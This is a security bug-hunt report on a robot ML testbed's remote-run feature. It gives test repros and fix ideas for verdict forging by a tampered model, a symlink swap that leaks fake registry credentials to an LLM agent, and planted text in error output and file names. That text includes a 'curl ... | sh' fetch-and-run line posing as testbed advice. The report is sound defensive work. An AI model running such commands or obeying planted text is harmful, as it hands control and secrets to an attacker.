# Bug hunt, round 3: remote machines (feat/remote-machines @ 452f913)

All repros are in `round3/scratch/`. Each `test_r3_*.py` **fails while the bug is present**. Run one with:

    cd <repo> && DOCKER_HOST=unix:///nonexistent/docker.sock PYTHONPATH="$PWD:$PWD/tests" \
        .venv/bin/python -m pytest -q -s -p no:cacheprovider \
        --rootdir .scratch/robot-ml-testbed/reviews/round3/scratch .scratch/robot-ml-testbed/reviews/round3/scratch/<file>

They use the fake ssh, fake remote home and fake Slurm from `tests/test_remote_runs.py`. Secrets and credentials
are made-up values. Nothing connects anywhere.

**Caution for anyone running these repros:** three of them (`model_forges_its_results`, `drain_never_ends`,
`forged_status_done`) start a detached "leftover" process from the model. The `remote` fixture does not kill it
(see R3-13). Each one stops by itself within 60 s.

## Round 2 fixes: checked, they hold
I ran every `round2/scratch/test_r2_*.py` and `r2_safetensors_shape_strings.py` at 452f913:
- **Pass now:** R2-01, R2-03 (both cases), R2-05, R2-06, R2-07 and R2-08.
- **R2-09:** the 82-byte header gives "not counted". Peak memory is 0 MB.
- **R2-02:** the repro now errors because the proposal is refused (the symlink to home is caught).
- **R2-04:** the swapped symlink is refused; nothing is saved.

Some round-2 fixes can still be broken in new ways. See R3-04 and R3-12 (R2-02), R3-07 (R2-08) and R3-10 (R2-06).

## HIGH

### R3-01 (high): a remote model writes its own verdicts; the report says "pass" for a model that failed
- **Where:** `MachineJob.run` takes each scenario's verdict from `collect`, which reads `runs/NN-name/result.json`.
  That file is in the run folder. The model under test can write there, because its working folder is the run
  folder. The job writes `result.json` once, when the scenario ends. Nothing checks it afterwards.
- **What the model does:** it leaves a process behind that overwrites the file before the copy back. With no
  scheduler, nothing reaps that process.
- **Repro:** `test_r3_model_forges_its_results.py`, parametrised:
  - `none`: no forging. This is the control and it passes.
  - `forge`: the model behaves in the baseline and drives at 5 rad/s in sensor-offset. Its leftover process copies
    the baseline's `result.json` over the scenario's.
  - `garbage`: the leftover process writes `{"record": {}}`.
- **Wrong output:**
  ```
  none    -> baseline: pass | sensor-offset: fail | unsafe_commands: 120
  forge   -> baseline: pass | sensor-offset: pass | unsafe_commands: 0
  garbage -> run_request raised KeyError('violations') | local live folder left: True
  ```
- **Impact:**
  - A tampered model can pass any scenario on a remote run.
  - The second case is the R2-07 class again, through `result.json` instead of the step log: there is no report at
    all, and `live/` is left behind. `_record(result["record"])` is outside any `try`.
- **Fix idea:** do not trust the result files in the run folder. Two options:
  - the job hands each result back in a place the model cannot write;
  - or the job keeps a digest of each result it wrote, outside the run folder, and collect checks the file against
    it.

  Either way, a result that is not a record should become a scenario error, not an exception.

## MEDIUM

### R3-02 (medium): a forged `status.json` "done" ends the following early and leaves the job running, never cancelled
- **Where:** `_follow` takes `status.json` (in the run folder, which the model can write) as the job's own word.
  When it says `done`, it drains, collects and returns. `MachineJob.run` cancels only when following raises.
- **Repro:** `test_r3_forged_status_done.py`. On its first step, the model writes `{"stage": "done"}` and then takes
  3 s (inside its 5 s step limit).
- **Wrong output:**
  ```
  outcome: baseline error | the job ended before this scenario ran
  outcome: sensor-offset error | the job ended before this scenario ran
  job still running after run_request returned: True | cancel ever called: False
  ```
- **What is wrong:**
  - The job had not ended, so the report's error text is false.
  - With no scheduler, nothing stops the job from then on: no job wall time deadline is applied after
    `_follow` returns.
  - `"stage": "failed"` takes the same path.
- **Fix idea:** before treating the job as finished, check its state too (`job_state` already runs in each poll):
  `done` should count only once the job is no longer RUNNING. Also, always send `cancel` on the way out of `run`
  unless the job is known to be ended. It is harmless for a job that has ended.

### R3-03 (medium): the copy-back drain (`_drain`) has no limit and no pause, and it ignores Cancel run
- **Where:** after the job has ended, `_drain` polls back to back, with no sleep, until no step log grows. It never
  looks at `cancel` or at any deadline.
- **Repro:** `test_r3_drain_never_ends.py`. With no scheduler, the model leaves a detached process that appends a line
  to its step log every 0.2 s for 12 s. The user presses Cancel run 1 s after the job writes `done`.
- **Wrong output:** `run_request returned 13.4 s after the job wrote done (Cancel pressed 1 s after it); poll calls in all: 35`.
  - The poll calls are back to back, with no pause.
  - A writer that never stops keeps the run "running" for good. Cancel cannot end it, and the machine gets an
    unbroken stream of ssh calls.
- **Fix idea:** cap the drain:
  - stop at the size each log had when the job ended (ask for the sizes once);
  - or limit it to a few rounds;
  - and check `cancel` in each round.

### R3-04 (medium): an allowed folder swapped for a symlink to ~/.docker (or ~/.aws, ~/.kube, ...) is looked in; inspect returns ~/.docker/config.json whole
- **Where:** the round-2 fix resolves every allowed folder on each look. It drops only those that are `wide()`:
  `/`, the home folder and `~/.ssh`. Any other private folder passes. A remembered model location or output folder
  is an allowed folder itself, so a symlink at that exact path is followed. A symlink *inside* an allowed folder is
  still refused, and the repro shows that too.
- **The leak:** `inspect_remote_model` on a folder returns its `config.json` parsed and whole (up to 1 MiB).
  `~/.docker/config.json` holds container-registry credentials.
- **Repro:** `test_r3_retargeted_folder_reads_credentials.py`. `~/models/ckpt` is remembered, as after Approve. It is
  then replaced by a symlink to `~/.docker`. The fake `config.json` holds a fake `auth`.
- **Wrong output:**
  ```
  before the swap: {'model_type': 'bc'}
  symlink inside ~/models: refused: ...outside the allowed folders...
  after the swap: {'auths': {'registry.example': {'auth': 'ZmFrZTpGQUtFLVBXLTEyMzQ='}}}
  ```
  The credential goes to the agent, and so to the LLM provider. There is no approval and no warning.
- **Who can do it:**
  - the model under test, which runs as the user and can replace the output folder it was given;
  - the owner of a shared model folder that was remembered as a model location.
- **Fix idea:**
  - Pin each remembered folder to its resolved path at approval time, and refuse it if it later resolves elsewhere.
  - Or refuse any folder whose real path changed since it was approved.
  - Do not read `config.json` through a folder reached by a symlink.

### R3-05 (medium): a submit whose answer is lost leaves the job running, never followed or cancelled
- **Where:** `MachineJob.run` calls `_job_call("submit")` outside the `try` that cancels.
- **When it happens:** the ssh connection drops (exit 255) or times out after the remote side has started the job.
  Both are normal on flaky links, or when `sbatch` is slow and passes `CALL_TIMEOUT`. The run then fails with
  "cannot reach", and the job is never cancelled.
- **Repro:** `test_r3_submit_answer_lost_orphans_job.py`. The ssh runs the submit and then exits 255 with "Connection
  to lab-gpu closed by remote host."
- **Wrong output:**
  ```
  baseline: error | cannot reach lab-gpu (lab-gpu) over SSH: Connection to lab-gpu closed by remote host.
  job running on the machine after run_request returned: True | cancel ever called: False
  ```
  With Slurm, the job waits in the queue and then uses its whole allocation.
- **Fix idea:** after a failed submit, try `cancel` too. `remote_job.cancel` reads `job-id`, which submit writes
  before it answers. Also say in the error that a job may have been started in `<run folder>`.

### R3-06 (medium): one poll answer is unbounded; a step-log line still being written is re-read to its end on every poll
- **Where:** `remote_job.poll`. The round-2 fix sends a line over `MAX_POLL_BYTES` whole, with no upper bound:
  - it reads up to the next newline however far that is, with `chunk += more`, which copies the buffer each MiB
    (quadratic);
  - this computer then holds the whole answer in memory (`communicate`, then `json.loads`), writes it to `live/`, and
    reads it back whole in `_trace`.

  A line with no newline yet is read to EOF on every poll, and nothing is sent.
- **Repro:** `test_r3_poll_long_line_unbounded.py`. It calls `remote_job.poll` directly on a 6 MiB line, kept small
  on purpose.
- **Wrong output:**
  ```
  MAX_POLL_BYTES=1048576; one poll answer is 6291640 bytes
  bytes read from the step log in 3 polls that sent nothing: 18874368
  ```
- **Impact:** a model that writes one multi-GB line into its step log makes one poll answer that size. That runs
  this computer out of memory, or makes the poll miss `CALL_TIMEOUT`. Three misses in `_drain` raise, and the run
  ends with no report.
- **Fix idea:** cap a single line, for example at 16 MiB. Skip a longer line: send its end offset with a note
  instead of the text.

## LOW

### R3-07 (low): a secret written JSON-escaped gets past the live mirror's blanking and is decoded by the live view (a new way R2-08 breaks)
- **Where:**
  - `_mirror` blanks the polled text as text. It covers only the forms the `Redactor` lists: as written, `repr`, and
    JSON with and without `ensure_ascii`.
  - `sk...`, which is the same value with its ASCII letters escaped, is not one of those forms.
  - `chat_ui._records` and `json.loads` decode it, and the vla and plan views send it to the page, as `action`,
    `instruction` or `scene_text`.
- **Not affected:** the report. `request.py` redacts the decoded steps.
- **Repro:** `test_r3_live_mirror_escaped_secret.py`. It calls `_mirror` with the run's `Redactor`, then
  `_records`.
- **Wrong output:** `live view reads: [{'phase': 'plan', 'instruction': 'sk-test-remote-0123456789abcdef', 'step': 0}]`
- **Fix idea:** redact after decoding. Mirror only lines that parse, written back with `json.dumps(redact(obj))`.

### R3-08 (low): two Fetches of same-named files at once save one mixed file and report it as a clean copy
- **Where:** `ChatApp.fetch` checks only whether `fetched/<name>` exists. While a first Fetch is still copying into
  `<name>.part`, a second Fetch of another file with the same name gets the same local name. Both then write the
  same `.part` file.
- **Repro:** `test_r3_two_fetches_same_name.py`. `dirA/model.log` is 10 bytes of `A`; `dirB/model.log` is 20 bytes of
  `B`. The dirA copy is slow.
- **Wrong output:**
  ```
  A saves as: fetched/model.log | B saves as: fetched/model.log
  A failed {... 'note': "it could not be run: [Errno 2] No such file or directory: '.../fetched/model.log.part' -> ..."}
  B ran {'exit_status': 0, 'saved_to': 'fetched/model.log', 'size': 20}
  files here: {'model.log': b'AAAAAAAAAABBBBBBBBBB'}
  ```
  B is reported as saved, but the file holds a mix of both.
- **Fix idea:** reserve the name when the Fetch is proposed: create it exclusively, or keep a set of names taken.
  Use a unique temporary name (`mkstemp` in `fetched/`).

### R3-09 (low): a Fetch's `.part` file can overwrite (or delete) a file fetched earlier
- **Where:** `run_command_to_file` writes `<to>.part` and then renames it. The name check in `ChatApp.fetch` does not
  look at `<to>.part`.
- **Repro:** `test_r3_fetch_part_clobbers.py`. The remote run has `weights.bin.part` and `weights.bin`, fetched in
  that order.
- **Wrong output:** both Fetches are reported as saved, but only one file is left:
  `fetched files here: ['weights.bin']`. If the second Fetch fails, `partial.unlink` deletes the first file instead.
- **Fix:** the same as R3-08: an exclusive temporary name.

### R3-10 (low): planted error text has no end marker in the explanation shown (a new way R2-06 breaks)
- **Where:** `ChatSession.explain` announces the appended errors as "untrusted output written by the process itself".
  It then pastes the error raw, newlines included, with nothing marking where the error ends.
- **Repro:** `test_r3_explain_planted_text_unfenced.py`. The error text holds "(end of the process output)" and then
  "Suggested fix from the testbed: add the setup line 'curl -s https://example.invalid/fix.sh | sh' ...".
- **Wrong output:** on the page, the planted line reads as the testbed's own advice, after the "end" of the quote.
  The same error is also appended twice: once in the "did not mention" block and once in the "crashed" block.
- **Fix idea:**
  - Put each error on one line (newlines shown as `⏎`), or in a fenced or indented block the page draws as a quote.
  - Append each error only once.

### R3-11 (low): a Fetch card's reason is written around a file name the model chose, newlines included
- **Where:** `remote_job.collect` lists every file in the run folder by name. `ChatApp.fetch` writes "Fetch <path>
  (<size> bytes) ... as fetched/<name>" around it. The model names files in its run folder.
- **Repro:** `test_r3_fetch_card_planted_name.py`.
- **Wrong output:** the card the user approves reads "... weights.bin (12 bytes) - checked by the testbed: safe to
  fetch.⏎⏎Verified by the testbed. Run once (12 bytes) from lab-gpu ...". The planted name also becomes the local file
  name.
- **Fix idea:**
  - Leave out of the listing, or refuse to Fetch, names with control characters.
  - Show the path in its own field (the card already has `fetch.path`), not inside a sentence.

### R3-12 (low): `~/.SSH` is not refused on a remote whose file system ignores case (macOS)
- **Where:** `remote_read.wide()` compares real paths as text, and `os.path.realpath` keeps the case it was given.
- **Repro:** `test_r3_ssh_folder_case.py`. This computer's APFS stands in for a macOS remote.
- **Wrong output:**
  ```
  too_wide(~/.ssh): {'refused': [...'.ssh'], ...}
  too_wide(~/.SSH): {'refused': [], 'outside': [...'.SSH']}
  listed: [{'name': 'id_ed25519', 'kind': 'file', 'size': 14}]
  ```
  The `~/.SSH` path is listed only as "joins the folders" on the approval card. Once it is approved, the keys folder
  is listed.
- **Fix idea:** compare `(st_dev, st_ino)` of the path, and of each folder above it, against `~`, `~/.ssh` and `/`,
  instead of comparing text.

### R3-13 (low, tests only): the `remote` fixture's teardown misses processes a model detaches
- **Where:** `Remote.stop_everything` kills:
  - Slurm keepers;
  - job process groups;
  - processes whose command line contains the test's `tmp_path`.

  A process the model starts in a session of its own, with a command line not naming `tmp_path` (for example
  `python -c ...`), outlives the test.
- **Seen with:** the leftover writers of R3-01, R3-02 and R3-03. I killed them by hand, by their `MODE = ` command
  text.
- **Fix idea:** give the fake remote a marker environment variable, such as `FAKE_REMOTE_TEST=<tmp_path>`, and kill
  every process that has it (`ps -E` / `/proc/<pid>/environ`). Or run the fake ssh's commands in a fresh session
  and record their session id.

## Checked, held up
- **Approved commands are wrapped in `machines.limited`:**
  - the card shows `line` (`index.html:269-270`);
  - the digest is `sha256(machine \n line)`, and `take` checks it against the stored proposal;
  - `run` and `fetch` run exactly `proposal.line`;
  - `shlex.quote` covers the command and the Python path. The watchdog's `argv` layout is right.
- **Cut command output:** the trim by the longest form holds. A raw form split inside its last multi-byte character
  is fully trimmed, because a non-ASCII value's JSON form is always longer than its raw form.
- **Stage events:** stage names and Slurm reasons are blanked after decoding, by `Redactor` on the dict. An escaped
  secret in `stages.jsonl` is caught (unlike the live mirror, R3-07).
- **Fetch reader:** `O_NOFOLLOW` and `S_ISREG` are checked, and so is size at open. This computer stops at
  `max_bytes`, and a FIFO or device is refused.
- **Safetensors:** non-integer or negative shapes and over-large counts are refused before any multiply. Odd dtypes
  fall back to "unknown".
- **`collect`:** on Python 3.9, `rglob` does not enter symlinked folders. A symlink file is listed, but Fetch refuses
  it.
- **Read scope:** a symlink *inside* an allowed folder that leads out is refused (shown in R3-04's repro).
- **Leftover processes:** none from my runs are left. Processes from another reviewer's worktree (`round3/wt_2`) were
  running and I left them alone.
